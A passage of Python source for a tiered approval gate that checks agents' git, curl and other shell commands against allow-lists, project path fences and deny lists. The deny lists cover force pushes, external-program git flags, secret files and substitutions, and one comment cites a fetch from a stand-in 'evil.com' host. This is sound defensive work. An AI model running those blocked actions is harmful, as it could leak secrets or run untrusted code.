        if not evaluate_project_path_fence(project, gdir, is_write=True, cwd=cwd)["allowed"]:
            return False
    joined = " ".join(str(t) for t in sub_args)
    if _GIT_DANGEROUS_FLAGS_RE.search(joined):
        return False
    if any(str(t).strip().lower().startswith("--force-with-lease=") for t in sub_args):
        return False
    lows = [str(t).strip().lower() for t in sub_args]
    for low in lows:
        if low in _OPS_GIT_FORBIDDEN_SUB_FLAGS or any(low.startswith(f + "=") for f in _OPS_GIT_FORBIDDEN_SUB_FLAGS):
            return False
    if sub == "push":
        if _is_git_push_to_protected_branch(tokens):
            return False
        positional = _git_push_positional_args(sub_args)
        # Require an explicit remote AND an explicit branch/refspec.
        if len(positional) < 2:
            return False
        if any(low in _OPS_GIT_PUSH_DANGEROUS_FLAGS for low in lows):
            return False
        if any(str(t).strip().startswith("+") for t in positional):
            return False
    elif sub == "reset":
        if any(low in ("--hard", "--merge") for low in lows):
            return False
    elif sub == "stash":
        if len(sub_args) != 1 or str(sub_args[0]).strip().lower() != "list":
            return False
    elif sub == "worktree":
        action = str(sub_args[0]).strip().lower() if sub_args else ""
        if action == "list":
            return True
        if action == "add":
            wt_path = _git_worktree_add_path(sub_args[1:])
            if not wt_path:
                return False
            return evaluate_project_path_fence(project, wt_path, is_write=True, cwd=cwd)["allowed"]
        return False
    elif sub == "remote":
        if sub_args and str(sub_args[0]).strip().lower() in _OPS_GIT_REMOTE_MUTATIONS:
            return False
    return True


def _preset_match_ops_curl(tokens: list[str], *, project=None) -> bool:
    args = [str(t) for t in tokens[1:]]
    urls = []
    idx = 0
    while idx < len(args):
        tok = args[idx]
        low = tok.lower()
        if tok == "--":
            idx += 1
            continue
        if not tok.startswith("-") or tok == "-":
            urls.append(tok)
            idx += 1
            continue
        if tok in _OPS_CURL_FORBIDDEN_SHORT_FLAGS or low in _OPS_CURL_FORBIDDEN_LONG_FLAGS:
            return False
        if any(low.startswith(flag + "=") for flag in _OPS_CURL_FORBIDDEN_LONG_FLAGS):
            return False
        if tok == "-X" or low == "--request":
            if idx + 1 >= len(args) or args[idx + 1].strip().upper() != "GET":
                return False
            idx += 2
            continue
        if tok.startswith("-X") and len(tok) > 2:
            if tok[2:].strip().upper() != "GET":
                return False
            idx += 1
            continue
        if low.startswith("--request="):
            if tok.split("=", 1)[1].strip().upper() != "GET":
                return False
            idx += 1
            continue
        if tok in _OPS_CURL_VALUE_SHORT_FLAGS or low in _OPS_CURL_VALUE_LONG_FLAGS:
            if idx + 1 >= len(args):
                return False
            val = args[idx + 1].strip()
            if tok in ("-H", "-w") or low in ("--header", "--write-out"):
                if val.startswith("@"):
                    return False
                if (tok == "-H" or low == "--header") and val.lower().startswith("host:"):
                    return False
            idx += 2
            continue
        if any(low.startswith(flag + "=") for flag in _OPS_CURL_VALUE_LONG_FLAGS):
            val = tok.split("=", 1)[1].strip()
            if low.startswith(("--header=", "--write-out=")):
                if val.startswith("@"):
                    return False
                if low.startswith("--header=") and val.lower().startswith("host:"):
                    return False
            idx += 1
            continue
        if low in _OPS_CURL_SAFE_LONG_FLAGS:
            idx += 1
            continue
        if tok.startswith("--"):
            return False
        # Short flag cluster: every letter must be safe, and none may take a value.
        letters = tok[1:]
        if not letters:
            return False
        if any(ch not in _OPS_CURL_SAFE_SHORT_LETTERS for ch in letters):
            return False
        idx += 1
    if not urls:
        return False
    for url in urls:
        try:
            parsed = urllib.parse.urlsplit(url)
            port = parsed.port
        except ValueError:
            return False
        if parsed.scheme != "https" or parsed.username or parsed.password:
            return False
        if port not in (None, 443):
            return False
        host = (parsed.hostname or "").lower()
        path = parsed.path or ""
        decoded_path = urllib.parse.unquote(path).replace("\\", "/")
        if ".." in decoded_path.split("/"):
            return False
        allowed_health_hosts = _resolve_ops_health_hosts(project)
        version_ok = host in allowed_health_hosts and path.rstrip("/") == "/api/version"
        betterstack_ok = host in _OPS_CURL_HOSTS_BETTERSTACK and path.startswith("/api/")
        if not (version_ok or betterstack_ok):
            return False
    return True


def _preset_match_app_ops(parsed_segments, *, project=None, cwd=None) -> bool:
    """Match the opt-in ``app-ops`` headless allow-list; every segment must qualify."""
    effective = [p for _i, p in _iter_effective_segments(parsed_segments)]
    if not effective:
        return False
    for _exe_base, exe_stem, tokens in effective:
        toks = [str(t) for t in tokens]
        for tok in toks:
            if "$(" in tok or "`" in tok or is_protected_secret_target(tok):
                return False
        if exe_stem == "gh":
            if not _preset_match_ops_gh(toks):
                return False
        elif exe_stem == "git":
            if not _preset_match_ops_git(toks, project=project, cwd=cwd):
                return False
        elif exe_stem in _PYTHON_EXES:
            if len(toks) < 2 or not _OPS_SCRIPT_RE.fullmatch(toks[1].strip()):
                return False
        elif exe_stem == "doctl":
            if len(toks) < 3 or toks[1].strip().lower() != "apps":
                return False
            if toks[2].strip().lower() not in ("get", "list-deployments", "logs"):
                return False
        elif exe_stem == "curl":
            if not _preset_match_ops_curl(toks, project=project):
                return False
        else:
            return False
    return True


_PRESET_MATCHERS = {
    "git-readonly": _preset_match_git_readonly,
    "git-local": _preset_match_git_local,
    "python-dev": _preset_match_python_dev,
    "web-deno-node": _preset_match_web_deno_node,
    "go-dev": _preset_match_go_dev,
    "shell-inspect": _preset_match_shell_inspect,
    "app-ops": _preset_match_app_ops,
}


def _match_enabled_preset(parsed_segments, presets, *, project=None, cwd=None) -> str:
    """Return the first enabled preset that matches every segment, else ''."""
    if not parsed_segments:
        return ""
    for name in ("git-readonly", "git-local", "python-dev", "web-deno-node", "go-dev", "shell-inspect", "app-ops"):
        if name not in presets:
            continue
        matcher = _PRESET_MATCHERS.get(name)
        if matcher is not None and matcher(parsed_segments, project=project, cwd=cwd):
            return name
    return ""


def _norm_shell_token(tok) -> str:
    text = str(tok or "").strip().strip("\"'").replace("\\", "/")
    for suffix in (".exe", ".cmd", ".bat", ".com", ".ps1"):
        if text.lower().endswith(suffix):
            text = text[: -len(suffix)]
            break
    return text.lower() if os.name == "nt" else text


def _segment_matches_shell_prefix(tokens, prefix_tokens) -> bool:
    """Match a segment against a ``Bash(prefix:*)`` rule using exact token equality."""
    if not prefix_tokens or len(tokens) < len(prefix_tokens):
        return False
    for i, prefix_tok in enumerate(prefix_tokens):
        seg_tok = _norm_shell_token(tokens[i])
        want = _norm_shell_token(prefix_tok)
        if seg_tok != want:
            return False
    return True


def _shell_rule_prefix(rule: str):
    """Parse ``Bash(git status:*)`` into (tool_name, prefix_tokens); None when not a shell rule."""
    m = re.match(r"^(Bash|PowerShell|run_command)\s*\((.*)\)$", str(rule or "").strip(), re.IGNORECASE)
    if not m:
        return None
    inner = m.group(2).strip()
    if inner.endswith(":*"):
        inner = inner[:-2].strip()
    if not inner:
        return None
    try:
        prefix_tokens = [t for t in shlex.split(inner, posix=True) if str(t).strip()]
    except ValueError:
        return None
    if not prefix_tokens:
        return None
    return m.group(1), prefix_tokens


def _file_rule_dir(rule: str):
    """Parse ``Read(dir/**)`` into (tool_name, dir_path); None when not a file rule."""
    text = str(rule or "").strip()
    m = _FILE_TOOL_CALL_RE.match(text)
    if not m:
        return None
    tool_head = text.split("(", 1)[0].strip()
    rule_tool = _FILE_TOOL_CANONICAL.get(tool_head.lower(), tool_head)
    inner = m.group(1).strip().replace("\\", "/")
    for suffix in ("/**", "/*"):
        if inner.endswith(suffix):
            inner = inner[: -len(suffix)]
            break
    if not inner or not rule_tool:
        return None
    return rule_tool, inner


def _file_rule_matches(rule: str, canonical_tool: str, target: str, project, cwd, *, is_write: bool) -> bool:
    parsed = _file_rule_dir(rule)
    if parsed is None or not target:
        return False
    rule_tool, rule_dir = parsed
    if rule_tool.lower() != canonical_tool.lower():
        return False
    resolved = _resolve_fence_path(target, cwd=cwd, project=project)
    if not _path_within(resolved, rule_dir):
        return False
    return evaluate_project_path_fence(project, str(resolved), is_write=is_write, cwd=cwd)["allowed"]


def _skill_rule_matches(rule: str, tool_input) -> bool:
    m = _SKILL_TOOL_CALL_RE.match(str(rule or "").strip())
    if not m:
        return False
    rule_name = m.group(1).strip().lstrip("/")
    name = ""
    if isinstance(tool_input, dict):
        for key in ("skill", "skill_name", "name"):
            val = tool_input.get(key)
            if isinstance(val, str) and val.strip():
                name = val.strip().lstrip("/")
                break
    elif isinstance(tool_input, str):
        name = tool_input.strip().lstrip("/")
    if not name:
        return False
    if rule_name.endswith(":*"):
        return name == rule_name[:-2] or name.startswith(rule_name[:-1])
    return name == rule_name


def _shell_rules_for_tool(rules, canonical_tool: str):
    out = []
    for rule in rules:
        parsed = _shell_rule_prefix(rule.get("rule"))
        if parsed is None:
            continue
        rule_tool, prefix_tokens = parsed
        if rule_tool.lower() != canonical_tool.lower():
            continue
        out.append((rule, prefix_tokens))
    return out


# --- wp-h9q.7: Autonomous in-fence shell evaluator -----------------------------------

_GATE0_URL_SCHEME_RE = re.compile(r"^[A-Za-z][A-Za-z0-9+.-]*://")
_GATE0_GIT_REFSPEC_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._+~^/-]*$")
_GATE0_NODE_INLINE_FLAGS = (
    "-e", "--eval", "-p", "--print", "-r", "--require", "--import", "--loader",
    # wp-h9q.7 P1-5: --env-file injects a secrets file into the runtime environment.
    "--env-file",
)
_GATE0_INPUT_REDIRECT_RE = re.compile(r"(?<![<>])<(?!=)\s*([^\s&|;<>]+)")


def _has_autonomous_shell_substitution(command: str) -> bool:
    """Quote-aware detector for substitutions, process substitutions and lone ``&``.

    Autonomous in-fence mode allows chains (``&&``, ``||``, ``;``, ``|``), but command
    substitution (``$()`` / backticks), process substitution (``<(`` / ``>(``), a
    background lone ``&`` (other than a ``2>&1`` stderr merge) and an unclosed quote all
    exit Tier 1.
    """
    quote = None
    i = 0
    n = len(command)
    while i < n:
        ch = command[i]
        if quote:
            if quote == '"' and ch == "\\":
                i += 2
                continue
            if ch == quote:
                quote = None
            i += 1
            continue
        if ch in ("'", '"'):
            quote = ch
            i += 1
            continue
        if ch == "\\" and i + 1 < n:
            i += 2
            continue
        if ch == "`" or command.startswith("$(", i):
            return True
        if command.startswith("<(", i) or command.startswith(">(" , i):
            return True
        if ch == "&":
            if command.startswith("&&", i):
                i += 2
                continue
            prev = command[i - 1] if i > 0 else ""
            nxt = command[i + 1] if i + 1 < n else ""
            if prev == ">" and (nxt == "" or nxt.isspace() or nxt.isdigit()):
                i += 1  # ``2>&1`` stderr merge, not a background job.
                continue
            return True
        i += 1
    return quote is not None  # unclosed quote: fail closed.


def _autonomous_fence_denial(target, *, is_write, reason_label=None) -> dict:
    """Tier-3 fail-closed result for one out-of-fence target (wp-h9q.7)."""
    label = reason_label or ("shell write" if is_write else "shell read")
    reason = f"{label} outside the project fence ('{target}') requires human approval"
    return {
        "tier": 3,
        "decision": "human_only",
        "reason": reason,
        "matched_preset": None,
        "matched_rule_id": None,
        "matched_rule": None,
        "tier3_reasons": [reason],
        "rule_id": "fail_closed:fence_violation",
        "fence_violation": True,
    }


#: wp-h9q.7 P1-1: flag tokens whose value is a write target — fence-checked as writes.
_GATE0_FLAG_WRITE_FLAGS = frozenset({
    "--output", "--out", "--target-directory", "--destination", "--out-file",
    "--filepath", "--log-file", "--write-out", "-o", "-t",
})
#: wp-h9q.7 P1-1: attached short flags (``-o<path>``, ``-O<path>``, ``-t<path>``)
#: whose value is a write target.
_GATE0_FLAG_WRITE_SHORT = frozenset({"-o", "-O", "-t"})
_GATE0_DRIVE_PREFIX_RE = re.compile(r"^[A-Za-z]:")


def _gate0_tier2_denial(reason: str) -> dict:
    """Tier-2 delegate result in the same shape as the evaluator's ``_t2`` (wp-h9q.7)."""
    return {
        "tier": 2,
        "decision": "delegate",
        "reason": reason,
        "matched_preset": None,
        "matched_rule_id": None,
        "matched_rule": None,
        "tier3_reasons": [],
    }


def _gate0_flag_value_is_path_like(val: str) -> bool:
    """True when a flag value looks like a filesystem path (not a URL, ref or bare word)."""
    val = str(val or "").strip().strip("\"'")
    if not val or _GATE0_URL_SCHEME_RE.match(val):
        return False
    return (
        "/" in val
        or "\\" in val
        or ".." in val
        or val.startswith("~")
        or _GATE0_DRIVE_PREFIX_RE.match(val) is not None
    )


def _gate0_flag_token_denial(raw: str, exe_stem: str, proj, cwd):
    """wp-h9q.7 P1-1: fence-check the value carried by a flag token.

    ``--flag=<path>`` and attached short-flag (``-f<path>``) values escaped the
    previous blind ``startswith("-")`` skip in the per-token fence loop. A
    path-like value outside the fence fails closed (write flags as writes,
    audited ``fail_closed:fence_violation``); a protected secret value is Tier 3;
    everything else (bare flags, URLs, git refspecs, in-fence paths) passes.
    """
    val = ""
    is_write = False
    if raw.startswith("--") and "=" in raw:
        flag, val = raw.split("=", 1)
        val = val.strip().strip("\"'")
        is_write = flag.lower() in _GATE0_FLAG_WRITE_FLAGS
    elif not raw.startswith("--") and len(raw) > 2:
        val = raw[2:].strip().strip("\"'")
        is_write = raw[:2] in _GATE0_FLAG_WRITE_SHORT
    else:
        return None
    if not val or _GATE0_URL_SCHEME_RE.match(val):
        return None
    if is_protected_secret_target(val):
        reason = f"protected secret target requires human approval ('{val}')"
        return {
            "tier": 3,
            "decision": "human_only",
            "reason": reason,
            "matched_preset": None,
            "matched_rule_id": None,
            "matched_rule": None,
            "tier3_reasons": [reason],
        }
    if exe_stem == "git" and _GATE0_GIT_REFSPEC_RE.match(val):
        return None  # git refspec-ish values (origin/main, HEAD~1, ...) are not paths.
    if not _gate0_flag_value_is_path_like(val):
        return None
    if not evaluate_project_path_fence(proj, val, is_write=is_write, cwd=cwd)["allowed"]:
        return _autonomous_fence_denial(val, is_write=is_write)
    return None


#: wp-h9q.7 P1-2: git flags that write files, run external programs or escape the
#: diff surface. Value-carrying ones fence-check their target; the rest deny Tier 2.
_GIT_OUTPUT_FLAGS = frozenset({"--output", "-o", "-O"})
_GIT_EXTERNAL_PROGRAM_FLAGS = frozenset({
    "--ext-diff", "--textconv", "--open-files-in-pager",
    "--exec", "--upload-pack", "--receive-pack",
})
#: wp-h9q.7 P1-3: git flags that force / hard-mutate / delete shared state — denied
#: on every autonomous-mode subcommand for every role. (``--all`` is deliberately
#: absent: it is read-only on log/branch, and clean/push are gated separately.)
_GIT_AUTONOMOUS_DANGEROUS_FLAGS = frozenset({
    "-f", "--force", "--force-with-lease", "--hard", "-D", "--delete", "--mirror",
})
#: wp-h9q.7 P1-3: subcommands every non-Pup role may run autonomously — read-only
#: inspection, plus safe local development writes.
_GIT_AUTONOMOUS_READONLY_SUBCOMMANDS = _GIT_READONLY_SUBCOMMANDS | frozenset({
    "symbolic-ref", "shortlog", "blame", "merge-base", "for-each-ref", "name-rev",
})
_GIT_AUTONOMOUS_LOCAL_WRITE_SUBCOMMANDS = frozenset({
    "add", "commit", "checkout", "switch", "restore", "cherry-pick",
})


def _git_autonomous_flag_denial(sub_args, proj, cwd):
    """wp-h9q.7 P1-2: deny dangerous / file-writing / external-program git flags.

    Applies to EVERY git subcommand for ALL roles, before any role gating.
    ``--output``/``-o``/``-O`` with an out-of-fence path target fail closed as a
    Tier-3 fence violation (audited ``fail_closed:fence_violation``); any other
    hit on these flags — plus the dangerous-flag set — is a Tier-2 delegate.
    """
    args = [str(t).strip() for t in (sub_args or [])]
    i = 0
    while i < len(args):
        tok = args[i]
        if tok == "--":
            break
        if not tok.startswith("-") or tok == "-":
            i += 1
            continue
        low = tok.lower()
        flag = low
        val = ""
        if low.startswith("--") and "=" in low:
            flag, val = low.split("=", 1)
        elif not low.startswith("--") and len(tok) > 2 and tok[:2] in ("-o", "-O"):
            flag = tok[:2]
            val = tok[2:].strip().strip("\"'")
        if flag in _GIT_OUTPUT_FLAGS:
            if not val and i + 1 < len(args) and not args[i + 1].startswith("-"):
                val = args[i + 1]
            if val and _gate0_flag_value_is_path_like(val):
                if not evaluate_project_path_fence(proj, val, is_write=True, cwd=cwd)["allowed"]:
                    return _autonomous_fence_denial(val, is_write=True)
            return _gate0_tier2_denial(
                f"git '{flag}' writes files or escapes the diff surface; "
                "requires delegated approval in autonomous in-fence mode"
            )
        if flag in _GIT_EXTERNAL_PROGRAM_FLAGS:
            return _gate0_tier2_denial(
                f"git '{flag}' can run external programs; "
                "requires delegated approval in autonomous in-fence mode"
            )
        base = low.split("=", 1)[0]
        if base in _GIT_AUTONOMOUS_DANGEROUS_FLAGS or low.startswith("--force-with-lease="):
            return _gate0_tier2_denial(
                f"git '{tok}' is a dangerous flag; "
                "requires delegated approval in autonomous in-fence mode"
            )
        i += 1
    return None


#: wp-4y0.57: the strict safe-flag allow-list for ``git push`` in autonomous
#: in-fence mode. Everything else (--no-verify, --all, --prune, --tags, -d,
#: --repo, --push-option, --signed, ...) is a Tier-2 delegate; force flags and
#: main/master pushes are already Tier 3 in the upstream red-line scan.
_GIT_PUSH_SAFE_FLAGS = frozenset({
    "-u", "--set-upstream", "-q", "--quiet", "-v", "--verbose", "--porcelain",
})
#: wp-4y0.57: a safe git remote NAME (``origin``, ``upstream`` — never a URL,
#: path, ``file://`` reference or traversal).
_GIT_PUSH_REMOTE_NAME_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$")
#: wp-4y0.57: a safe push refspec source/destination name (branch or
#: refs/heads/* shape; the literal HEAD source is special-cased separately).
_GIT_PUSH_REF_NAME_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._/-]{0,200}$")
#: wp-4y0.57: refspec destinations that are never autonomously pushable.
_GIT_PUSH_PROTECTED_REFS = frozenset({"main", "master"})


def _git_push_refspec_denial(refspec):
    """Tier-2 denial when one ``git push`` refspec is not a safe, explicit,
    non-force, non-delete feature-branch push (wp-4y0.57), else None.

    Leading ``+`` (force) and ``:`` (delete) refspecs, ``refs/tags/*`` targets,
    a bare ``HEAD`` (implicit destination could be a protected branch) and any
    destination normalising to ``main`` / ``master`` are all denied. A bare name
    that happens to be a local tag would push that tag — tags are additive and
    every tag-deleting / tag-forcing shape stays denied, so that residual risk
    is accepted (documented in the PR's Known limits).
    """
    text = str(refspec or "").strip()
    if not text:
        return _gate0_tier2_denial(
            "git push with an empty refspec requires delegated approval "
            "in autonomous in-fence mode"
        )
    if text[0] == "+":
        return _gate0_tier2_denial(
            f"git push force refspec '{text}' requires delegated approval "
            "in autonomous in-fence mode"
        )
    if text[0] == ":":
        return _gate0_tier2_denial(
            f"git push delete refspec '{text}' requires delegated approval "
            "in autonomous in-fence mode"
        )
    src, sep, dst = text.partition(":")
    if not sep:
        if text.upper() == "HEAD":
            return _gate0_tier2_denial(
                "git push HEAD without an explicit destination branch requires "
                "delegated approval in autonomous in-fence mode (the implicit "
                "destination could be a protected branch)"
            )
        src, dst = text, text
    if src.startswith("refs/tags/") or dst.startswith("refs/tags/"):
        return _gate0_tier2_denial(
            f"git push tag refspec '{text}' requires delegated approval "
            "in autonomous in-fence mode"
        )
    if dst.upper() == "HEAD":
        return _gate0_tier2_denial(
            f"git push refspec '{text}' targets HEAD, which is not an explicit "
            "destination branch; requires delegated approval in autonomous "
            "in-fence mode"
        )
    src_name = src[len("refs/heads/"):] if src.startswith("refs/heads/") else src
    if src != "HEAD" and (
        not _GIT_PUSH_REF_NAME_RE.match(src_name) or ".." in src_name.split("/")
    ):
        return _gate0_tier2_denial(
            f"git push refspec '{text}' has an unsafe source; requires delegated "
            "approval in autonomous in-fence mode"
        )
    dst_name = dst[len("refs/heads/"):] if dst.startswith("refs/heads/") else dst
    if (
        not _GIT_PUSH_REF_NAME_RE.match(dst_name)
        or ".." in dst_name.split("/")
        or _normalize_ref_destination(dst) in _GIT_PUSH_PROTECTED_REFS
    ):
        return _gate0_tier2_denial(
            f"git push refspec '{text}' does not target a safe feature branch "
            "(never main/master); requires delegated approval in autonomous "
            "in-fence mode"
        )
    return None


def _git_push_autonomous_denial(sub_args):
    """wp-4y0.57: strict safe-feature-branch allow-list for ``git push`` in
    autonomous in-fence mode (non-Pup roles only — the caller gates Pups out).

    A push rides Tier 1 only when EVERY rule holds: every flag is on the strict
    safe allow-list (-u/--set-upstream, -q/--quiet, -v/--verbose, --porcelain);
    an explicit remote NAME is given (no URL / path / traversal); at least one
    explicit non-force, non-delete refspec follows it targeting a safe feature
    branch (never main/master, never refs/tags/*, never a bare HEAD). Anything
    else is a Tier-2 delegate. Force pushes and pushes to main/master are
    already Tier 3 in the upstream red-line scan.
    """
    positional = []
    for tok in [str(t) for t in (sub_args or [])]:
        if tok.startswith("-") and tok != "-":
            if tok.lower() in _GIT_PUSH_SAFE_FLAGS:
                continue
            return _gate0_tier2_denial(
                f"git push flag '{tok}' is not on the safe autonomous push "
                "allow-list (-u/--set-upstream, -q/--quiet, -v/--verbose, "
                "--porcelain); requires delegated approval in autonomous "
                "in-fence mode"
            )
        positional.append(tok)
    if len(positional) < 2:
        return _gate0_tier2_denial(
            "git push without an explicit remote and refspec requires delegated "
            "approval in autonomous in-fence mode (implicit pushes are never "
            "allowed)"
        )
    remote = positional[0]
    if not _GIT_PUSH_REMOTE_NAME_RE.match(remote):
        return _gate0_tier2_denial(
            f"git push remote '{remote}' is not a safe remote name (no URL, "
            "path or traversal); requires delegated approval in autonomous "
            "in-fence mode"
        )
    for refspec in positional[1:]:
        denial = _git_push_refspec_denial(refspec)
        if denial is not None:
            return denial
    return None


#: wp-4y0.59: the strict safe-flag allow-list for ``git fetch`` in autonomous
#: in-fence mode. Everything else is a Tier-2 delegate. ``--depth`` is handled
#: separately below because it carries a value (``--depth=<N>`` / ``--depth <N>``).
#: Force / dangerous flags (-f/--force/--mirror), external-program flags
#: (--upload-pack/--exec/--receive-pack) and the -o output flag are already
#: Tier 2 in the upstream ``_git_autonomous_flag_denial`` scan; they are listed
#: in the denial message only, never in the allow-list. The bulk-tag flags
#: ``-t``/``--tags`` (fetch every tag) are NOT on the list and stay denied,
#: while ``--no-tags`` / ``-n`` (do not fetch all tags) and ``--dry-run`` are
#: safe and allowed. A bare ``git fetch`` with no positional args fetches ONLY
#: the current branch's single configured upstream remote (default ``origin``,
#: trusting the repo's ``remote.<name>.fetch`` refspecs just like
#: ``git fetch origin``) — it is not a bulk fetch; ``--all`` / ``--multiple``
#: stay denied.
_GIT_FETCH_SAFE_FLAGS = frozenset({
    "-q", "--quiet", "-v", "--verbose", "--no-tags", "--no-auto-gc",
    "--no-recurse-submodules", "--dry-run", "-n", "--porcelain", "--atomic",
})
#: wp-4y0.59: a positive-integer ``--depth`` value (no leading zero, never 0).
_GIT_FETCH_DEPTH_VALUE_RE = re.compile(r"^[1-9][0-9]*$")


def _git_fetch_refspec_denial(refspec):
    """Tier-2 denial when one ``git fetch`` refspec is not a plain, safe ref
    name (wp-4y0.59), else None.

    Unlike push, fetching is download-only: a plain branch / tag / ref name
    (including ``main`` / ``master``) updates FETCH_HEAD and the remote-tracking
    refs, never a local branch, so it is safe. What is denied is anything that
    could rewrite a local ref or escape the ref namespace: a leading ``+``
    (force), any ``:`` (a ``<src>:<dst>`` refmap could overwrite a local branch
    such as main/master), a ``..`` revision range, or a name that is not a plain
    ref (URLs, paths, ``~``/``^`` revision notation, traversal).
    """
    text = str(refspec or "").strip()
    if not text:
        return _gate0_tier2_denial(
            "git fetch with an empty refspec requires delegated approval "
            "in autonomous in-fence mode"
        )
    if text[0] == "+":
        return _gate0_tier2_denial(
            f"git fetch force refspec '{text}' requires delegated approval "
            "in autonomous in-fence mode"
        )
    if ":" in text:
        return _gate0_tier2_denial(
            f"git fetch refspec '{text}' rewrites a local ref (a ':' refmap "
            "could overwrite a local branch); requires delegated approval in "
            "autonomous in-fence mode"
        )
    if ".." in text:
        return _gate0_tier2_denial(
            f"git fetch refspec '{text}' is a revision range, not a plain "
            "ref; requires delegated approval in autonomous in-fence mode"
        )
    if not _GIT_PUSH_REF_NAME_RE.match(text):
        return _gate0_tier2_denial(
            f"git fetch refspec '{text}' is not a plain ref name; requires "
            "delegated approval in autonomous in-fence mode"
        )
    return None


def _git_fetch_autonomous_denial(sub_args):
    """wp-4y0.59: strict safe-fetch allow-list for ``git fetch`` in autonomous
    in-fence mode (non-Pup roles only — the caller gates Pups out).

    A fetch rides Tier 1 only when EVERY rule holds: every flag is on the strict
    safe allow-list (-q/--quiet, -v/--verbose, --no-tags, --no-auto-gc,
    --no-recurse-submodules, --dry-run, -n, --porcelain, --atomic) or is
    ``--depth=<N>`` / ``--depth <N>`` with a positive integer; and — after an
    optional ``--`` separator (S2: every token past it is a positional name,
    never a flag) — the positional args are either none, or one safe remote
    NAME (the same ``_GIT_PUSH_REMOTE_NAME_RE`` the push gate uses — no URL /
    path / traversal), optionally followed by plain ref names (no ``+`` force,
    no ``:`` refmap, no ``..`` range). A bare ``git fetch`` with no positional
    args fetches ONLY the current branch's single configured upstream remote
    (default ``origin``) — it is not a bulk fetch; ``--all`` / ``--multiple``
    stay denied. Anything else is a Tier-2 delegate. Force / mirror /
    external-program fetch flags are already Tier 2 in the upstream flag scan;
    prune, the bulk-tag flags ``-t``/``--tags`` and any unrecognized flag are
    off this allow-list; URL / path remotes fail the remote-name check here
    (or the path fence above).
    """
    positional = []
    tokens = [str(t) for t in (sub_args or [])]
    i = 0
    while i < len(tokens):
        tok = tokens[i]
        i += 1
        if tok == "--":
            # wp-4y0.59 S2: after the positional separator every remaining token
            # is a remote / refspec NAME, never a flag again — ``git fetch --
            # origin`` is safe, while ``git fetch -- --prune`` and ``git fetch --
            # https://evil.com/x.git`` land on the positional checks below.
            positional.extend(tokens[i:])
            break
        if tok.startswith("-") and tok != "-":
            low = tok.lower()
            if low.startswith("--depth="):
                if _GIT_FETCH_DEPTH_VALUE_RE.match(low.split("=", 1)[1]):
                    continue
                return _gate0_tier2_denial(
                    f"git fetch '{tok}' is not a positive-integer depth; "
                    "requires delegated approval in autonomous in-fence mode"
                )
            if low == "--depth":
                if i < len(tokens) and _GIT_FETCH_DEPTH_VALUE_RE.match(tokens[i]):
                    i += 1  # consume the separate value token
                    continue
                return _gate0_tier2_denial(
                    "git fetch '--depth' requires a positive-integer value; "
                    "requires delegated approval in autonomous in-fence mode"
                )
            if low in _GIT_FETCH_SAFE_FLAGS:
                continue
            return _gate0_tier2_denial(
                f"git fetch flag '{tok}' is not on the safe autonomous fetch "
                "allow-list (-q/--quiet, -v/--verbose, --no-tags, --no-auto-gc, "
                "--no-recurse-submodules, --depth=<N>, --dry-run, -n, "
                "--porcelain, --atomic); requires delegated approval in "
                "autonomous in-fence mode"
            )
        positional.append(tok)
    if not positional:
        # Bare `git fetch`: no positional args — git fetches ONLY the current
        # branch's single configured upstream remote (default `origin`), never
        # every remote the way the denied `--all` would.
        return None
    remote = positional[0]
    if not _GIT_PUSH_REMOTE_NAME_RE.match(remote):
        return _gate0_tier2_denial(
            f"git fetch remote '{remote}' is not a safe remote name (no URL, "
            "path or traversal); requires delegated approval in autonomous "
            "in-fence mode"
        )
    for refspec in positional[1:]:
        denial = _git_fetch_refspec_denial(refspec)
        if denial is not None:
            return denial
    return None


def _git_autonomous_subcommand_denial(
    sub, sub_args, tokens, exe_base, exe_stem, proj, cwd, *, caller_role, shell_rules
):
    """wp-h9q.7 P1-3: role-aware git subcommand allow-list for autonomous mode.

    A ``worktree add`` target is fence-checked for EVERY role before role gating,
    so an out-of-fence target fails closed as a fence violation even for Pups.
    Pup/reviewer/worker keep the strict read-only preset. Every other role gets
    read-only inspection plus safe local development writes; ``branch``/``tag``/
    ``worktree``/``stash``/``remote`` are restricted; ``push`` is gated by the
    wp-4y0.57 strict safe-feature-branch allow-list and ``fetch`` by the
    wp-4y0.59 strict safe-fetch allow-list (app-ops no longer grants either in
    autonomous mode — the allow-lists are stricter: push also denies ``:delete``
    refspecs and a bare HEAD, fetch also denies ``--prune``/URL remotes/``:``
    refmaps); everything else (``config``, ``pull``, ``reset``, ``rebase``,
    ``clean``, ``gc``, ``filter-branch``, ``submodule``, ``merge``, ...) is
    denied unless the opt-in ``app-ops`` preset or an explicit project rule
    allow-lists it.
    """
    # worktree add target fence — EVERY role, before the pup guard.
    if sub == "worktree" and sub_args and str(sub_args[0]).strip().lower() == "add":
        wt_path = _git_worktree_add_path([str(t) for t in sub_args[1:]])
        if not wt_path:
            return _gate0_tier2_denial(
                "git worktree add without a target requires delegated approval "
                "in autonomous in-fence mode"
            )
        if not evaluate_project_path_fence(proj, wt_path, is_write=True, cwd=cwd)["allowed"]:
            return _autonomous_fence_denial(wt_path, is_write=True)

    if caller_role in _PUP_ROLES:
        if not _preset_match_git_readonly([(exe_base, exe_stem, tokens)], project=proj, cwd=cwd):
            return _gate0_tier2_denial("Pup role cannot run mutating git command")
        return None

    if sub in _GIT_AUTONOMOUS_READONLY_SUBCOMMANDS or sub in _GIT_AUTONOMOUS_LOCAL_WRITE_SUBCOMMANDS:
        return None

    if sub == "worktree":
        # list is read-only; add (in-fence, checked above) is a safe local write.
        action = str(sub_args[0]).strip().lower() if sub_args else ""
        if action in ("list", "add"):
            return None
        return _gate0_tier2_denial(
            f"git worktree {action or '(no action)'} requires delegated approval "
            "in autonomous in-fence mode"
        )

    if sub == "branch":
        for arg in sub_args:
            low_a = str(arg).strip().lower()
            if not low_a or not low_a.startswith("-"):
                continue  # positional branch names / start points: creation is allowed
            base_flag = low_a.split("=", 1)[0]
            if base_flag in _GIT_READONLY_BRANCH_FLAGS or low_a.startswith("--format="):
                continue
            return _gate0_tier2_denial(
                f"git branch '{low_a}' requires delegated approval "
                "in autonomous in-fence mode"
            )
        return None

    if sub == "tag":
        lows = [str(a).strip().lower() for a in sub_args]
        if not lows:
            return None  # bare `git tag` lists every tag
        if any(a in ("-d", "--delete") for a in lows):
            return _gate0_tier2_denial(
                "git tag -d/--delete requires delegated approval "
                "in autonomous in-fence mode"
            )
        if len(lows) == 1 and lows[0] in ("-l", "--list"):
            return None
        return _gate0_tier2_denial(
            "git tag creation / inspection beyond -l requires delegated approval "
